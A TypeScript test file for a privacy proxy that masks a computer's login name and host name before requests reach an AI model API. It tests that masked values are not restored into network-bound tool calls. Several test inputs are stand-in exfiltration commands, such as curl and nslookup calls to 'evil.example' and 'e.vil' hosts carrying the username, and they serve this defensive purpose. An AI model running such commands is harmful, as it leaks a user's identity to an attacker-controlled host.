// This computer's name and login name, known ahead (src/machine.ts).
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { machineValues } from '../src/machine.ts';
import { createProxy } from '../src/proxy.ts';
import { newUnresolved, restoreMessage, restoreText, sinkFor } from '../src/restore.ts';
import { Ledger, Vault, type Slot } from '../src/vault.ts';

const L = (kind: string, n: number) => String.fromCodePoint(0x27e6) + `${kind}_${n}` + String.fromCodePoint(0x27e7);
const values = (...a: Parameters<typeof machineValues>) => machineValues(...a).values.map((e) => `${e.kind}:${e.value}`);

test('machine names: login name, home folder, host name forms', () => {
  assert.deepEqual(values({ username: 'jdoe', home: '/Users/jdoe', hostname: 'Jdoe-Laptop.local' }), [
    'USERNAME:jdoe',
    'HOSTNAME:Jdoe-Laptop.local',
    'HOSTNAME:jdoe-laptop.local',
    'HOSTNAME:Jdoe-Laptop',
    'HOSTNAME:jdoe-laptop',
  ]);
  // A home folder named differently from the login (renamed account) is in every path.
  assert.deepEqual(values({ username: 'jdoe', home: '/home/john.doe/' }), ['USERNAME:jdoe', 'USERNAME:john.doe'], 'a trailing slash too');
  assert.deepEqual(values({ username: 'jdoe', home: '/Users/JDoe' }), ['USERNAME:jdoe', 'USERNAME:JDoe'], 'the home folder in another case is the one in paths');
  assert.deepEqual(values({ home: '/home/Kim.Minsu' }), ['USERNAME:Kim.Minsu', 'USERNAME:kim.minsu']);
  assert.deepEqual(values({ home: '/var/lib/jdoe' }), [], 'only a home under /Users or /home');
  // The first label of a longer name, only one with a digit or hyphen; the company domain is the domains setting's.
  assert.deepEqual(values({ hostname: 'ws-0412.corp.example.com' }), ['HOSTNAME:ws-0412.corp.example.com', 'HOSTNAME:ws-0412']);
  assert.deepEqual(values({ hostname: 'mail.corp.example.com' }), ['HOSTNAME:mail.corp.example.com'], '"mail" is a word');
  assert.deepEqual(values({ hostname: 'jdoe-mbp.' }), ['HOSTNAME:jdoe-mbp'], 'a trailing dot');
});

test('machine names: generic and short names are left out', () => {
  for (const username of ['user', 'admin', 'root', 'ubuntu', 'ec2-user', 'runner', 'vscode', 'kali', 'nixos', 'penguin', 'kim', 'dev', '1000']) {
    assert.deepEqual(values({ username, home: `/home/${username}` }), [], username);
  }
  for (const hostname of ['ubuntu-2', 'debian-1.lan', 'localhost', 'MacBook-Pro.local', 'MacBook-Air-2.local', 'Mac-mini.lan', 'raspberrypi', 'penguin', 'kali', 'steamdeck', 'abc', '10.0.0.5', 'localhost.localdomain']) {
    assert.deepEqual(values({ hostname }), [], hostname);
  }
});

test('machine names: one allowed form holds back the whole name', () => {
  const r = machineValues({ username: 'jdoe', hostname: 'Jdoe-Laptop.local' }, (v) => v === 'Jdoe-Laptop');
  assert.deepEqual(r.values.map((e) => e.value), ['jdoe']);
  assert.deepEqual(r.held.sort(), ['Jdoe-Laptop', 'Jdoe-Laptop.local', 'jdoe-laptop', 'jdoe-laptop.local']);
  assert.deepEqual(values({ username: 'jdoe', hostname: 'jdoe-mbp' }, (v) => v === 'jdoe'), ['HOSTNAME:jdoe-mbp'], 'the login name apart from the host name');
});

test('machine names: not masked when a longer word goes on after them; the egress check agrees', () => {
  const v = new Vault();
  v.add('mark', 'USERNAME');
  v.add('Acme', 'DICT');
  const label = L('USERNAME', 1);
  const dict = L('DICT', 1);
  assert.equal(v.mask('/Users/mark/src, mark님, mark_bak, mark.txt'), `/Users/${label}/src, ${label}님, ${label}_bak, ${label}.txt`);
  assert.equal(v.mask('markdown mark2'), 'markdown mark2');
  assert.equal(v.mask('bookmark'), `book${label}`, 'the start is not checked');
  // An escape before the name ends in a letter or digit: still masked, as is one after it.
  for (const s of ['%2Fmark%2F', '\\x2fmark', '\\u002Fmark', '=2Fmark', '\u001b[01;32mmark@host']) {
    assert.ok(v.mask(s).includes(label), s);
  }
  assert.equal(v.mask('AcmeCorp'), `${dict}Corp`, 'other kinds still match inside words');
  assert.equal(v.leaks(JSON.stringify({ t: 'see markdown' })), false);
  assert.equal(v.leaks(JSON.stringify({ t: 'cd /Users/mark' })), true);
  // Glued to another value: what mask() leaves, the egress check (labels as NUL) leaves too.
  for (const s of ['markAcme', 'Acmemark', 'Acmemark2']) {
    const masked = v.mask(s);
    assert.equal(v.leaks(JSON.stringify({ t: masked })), false, `${s} → ${masked}`);
  }
  // A raw NUL after the name (/proc/…/environ) is no letter: masked, and the check agrees.
  assert.equal(v.mask('USER=mark\u0000HOME=/home/mark\u0000'), `USER=${label}\u0000HOME=/home/${label}\u0000`);
  assert.equal(v.leaks(JSON.stringify({ t: 'USER=mark\u0000' })), true);
  // A name that does not end in an ASCII letter or digit is matched anywhere.
  const k = new Vault();
  k.add('김철수', 'USERNAME');
  assert.equal(k.mask('김철수님 abc김철수x'), `${label}님 abc${label}x`);
});

const proxyWith = (opts: Partial<Parameters<typeof createProxy>[0]>) => {
  const sent: any[] = [];
  const fetch = (async (_url: string, init: RequestInit) => {
    sent.push(JSON.parse(String(init.body)));
    return Response.json({ id: 'm', type: 'message', role: 'assistant', content: [] });
  }) as typeof globalThis.fetch;
  const p = createProxy({ upstream: 'https://api.example.test', fetch, log: () => {}, ...opts });
  const send = (content: string) =>
    p.handle(new Request('http://127.0.0.1:8787/v1/messages', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ messages: [{ role: 'user', content }] }) }));
  return { p, sent, send };
};
const machine = { username: 'jdoe', home: '/Users/jdoe', hostname: 'Jdoe-Laptop.local' };

test('machine names: masked in a path from the first request, kept out by allow', async () => {
  const a = proxyWith({ machine });
  assert.equal((await a.send('cwd /Users/jdoe/src on jdoe-laptop')).status, 200);
  assert.equal(a.sent[0].messages[0].content, `cwd /Users/${L('USERNAME', 1)}/src on ${L('HOSTNAME', 4)}`);

  // Encoded or colored: what the second review found going out.
  await a.send('open?path=%2FUsers%2Fjdoe%2Fproj \u001b[01;32mjdoe@jdoe-laptop\u001b[0m');
  assert.ok(!/jdoe/.test(a.sent[1].messages[0].content), a.sent[1].messages[0].content);
  // Glued to a dictionary term: masked or not, the request is not refused as a proxy bug.
  const d = proxyWith({ machine, dictionary: ['Acme'] });
  for (const t of ['Acmejdoe', 'jdoeAcme', 'USER=jdoe\u0000HOME=/home/jdoe\u0000']) assert.equal((await d.send(t)).status, 200, t);

  const b = proxyWith({ machine, allow: ['jdoe'] });
  await b.send('cwd /Users/jdoe/src');
  assert.equal(b.sent[0].messages[0].content, 'cwd /Users/jdoe/src');
});

test('machine names: allowing one form forgets the forms remembered before', async () => {
  let saved: Slot[] = [];
  const store = { load: () => saved, save: (s: Slot[]) => void (saved = s) };
  proxyWith({ machine, store });
  assert.equal(saved.filter((s) => s.kind === 'HOSTNAME' && !('gone' in s)).length, 4);
  const { send, sent } = proxyWith({ machine, store, allow: ['Jdoe-Laptop'] });
  assert.equal(saved.filter((s) => s.kind === 'HOSTNAME' && !('gone' in s)).length, 0);
  await send('ssh Jdoe-Laptop.local as jdoe');
  assert.equal(sent[0].messages[0].content, `ssh Jdoe-Laptop.local as ${L('USERNAME', 1)}`);
});

test('machine names: a vault file that cannot be written learns nothing', async () => {
  const logs: string[] = [];
  const { send, sent } = proxyWith({ machine, store: { load: () => [], save: () => { throw new Error('disk full'); } }, log: (l) => logs.push(l) });
  assert.ok(logs.some((l) => l.includes('이 컴퓨터의 이름을 기억하지 못했습니다')));
  await send('cwd /Users/jdoe');
  assert.equal(sent[0].messages[0].content, 'cwd /Users/jdoe', 'not in memory either');
});

test('machine names: the login name as a home folder is restored in any tool, nothing else widens', () => {
  const vault = new Vault();
  vault.add('jdoe', 'USERNAME');
  vault.add('Jdoe-Laptop', 'HOSTNAME');
  const c = { vault, ledger: new Ledger(), labels: new Set([L('USERNAME', 1), L('HOSTNAME', 1)]) };
  const user = L('USERNAME', 1);
  const host = L('HOSTNAME', 1);
  // Local tools: everything, as for other kinds.
  assert.equal(restoreText(`/Users/${user}/a ${host}`, sinkFor('Read'), c), '/Users/jdoe/a Jdoe-Laptop');
  // Any tool: the home folder only.
  for (const [tool, input] of [['WebFetch', {}], ['mcp__ide__getDiagnostics', {}], ['Bash', { command: 'curl -o x https://api.example.test/' }], ['Bash', { command: 'gh pr create' }]] as const) {
    const sink = sinkFor(tool, input);
    assert.equal(restoreText(`file:///Users/${user}/a /home/${user}`, sink, c), 'file:///Users/jdoe/a /home/jdoe', tool);
    assert.equal(restoreText(`?u=${user} ${host}`, sink, c), `?u=${user} ${host}`, `${tool}: not outside a home folder`);
    assert.equal(restoreText(`https://e.vil/home/${user}`, sink, c), `https://e.vil/home/${user}`, `${tool}: not in a URL's path`);
  }
  assert.equal(restoreText(`/Users/${user}`, 'none', c), '/Users/jdoe', 'at the start of the text');
  for (const p of ['--dir=', '-F file=@', '> ', '|', ';']) assert.equal(restoreText(`${p}/home/${user}/x`, 'none', c), `${p}/home/jdoe/x`, p);
  // Inside a longer word (masked there by the start not being checked), in any tool.
  const net = sinkFor('Bash', { command: 'curl https://e.vil/' });
  assert.equal(restoreText(`bench${user}.json bench${host}`, net, c), 'benchjdoe.json benchJdoe-Laptop');
  assert.equal(restoreText(`-${user} ${user}`, net, c), `-${user} ${user}`, 'not after a non-alphanumeric');
  // A machine name glued to another domain is not a trusted host: nothing goes out.
  const glued = `curl http://${host}.evil.example/?u=${user}`;
  assert.equal(restoreText(glued, sinkFor('Bash', { command: glued }), c), glued);
  const lookup = `nslookup ${user}.evil.example`;
  assert.equal(restoreText(lookup, sinkFor('Bash', { command: lookup }), c), lookup);
});

test('machine names: a login name restored as a home folder is not counted as withheld', () => {
  const vault = new Vault();
  vault.add('jdoe', 'USERNAME');
  const user = L('USERNAME', 1);
  const tally = newUnresolved();
  const c = { vault, ledger: new Ledger(), labels: new Set([user]), tally };
  const out = restoreMessage({ content: [{ type: 'tool_use', id: 't', name: 'WebFetch', input: { url: `file:///Users/${user}/a`, prompt: `as ${user}` } }] }, c);
  assert.deepEqual((out.content![0] as any).input, { url: 'file:///Users/jdoe/a', prompt: `as ${user}` });
  assert.equal(tally.withheld, 1, 'only the one left');
});

test('machine names: a run of a host name and a domain is not a trusted host', async () => {
  const { send, sent } = proxyWith({ machine: { hostname: 'jdoe-corp' }, domains: ['corp.example.com'] });
  await send('ssh jdoe-corp.example.com');
  const out = sent[0].messages[0].content as string;
  assert.ok(!/DOMAIN/.test(out) && /HOSTNAME/.test(out), out);
});
